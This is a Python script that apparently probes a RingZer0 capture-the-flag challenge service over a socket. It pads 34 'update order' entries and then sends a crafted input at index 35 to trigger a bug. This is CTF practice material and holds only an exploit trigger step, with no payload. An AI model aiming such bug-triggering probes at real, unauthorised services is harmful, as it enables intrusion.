#!/usr/bin/env python3
import socket
import time

HOST = "challenges.ringzer0ctf.com"
PORT = 10235


def recv_until(sock, marker, timeout=5.0):
    sock.setblocking(False)
    out = b""
    end = time.time() + timeout
    while time.time() < end and marker not in out:
        try:
            d = sock.recv(8192)
            if not d:
                return out + b"\n[EOF]\n"
            out += d
        except BlockingIOError:
            time.sleep(0.01)
    sock.setblocking(True)
    return out


def update(sock, idx, data):
    sock.sendall(b"3\n")
    a = recv_until(sock, b"Order ID:")
    sock.sendall(str(idx).encode() + b"\n")
    b = recv_until(sock, b"Order information:")
    sock.sendall(data + b"\n")
    c = recv_until(sock, b"Your option:", 3.0)
    return a + b + c


with socket.create_connection((HOST, PORT), timeout=5) as s:
    print(recv_until(s, b"Your option:").decode("latin1", "replace"), flush=True)
    for i in range(1, 35):
        out = update(s, i, b"PAD")
        if b"Your option:" not in out:
            print("failed before trigger", i, out.decode("latin1", "replace"), flush=True)
            raise SystemExit
    print("triggering", flush=True)
    out = update(s, 35, b"AAAAAAAA")
    print(out.decode("latin1", "replace"), flush=True)
    for payload in [b"\n", b"1\n", b"4\n"]:
        print("send", repr(payload), flush=True)
        s.sendall(payload)
        print(recv_until(s, b"Your option:", 2.0).decode("latin1", "replace"), flush=True)
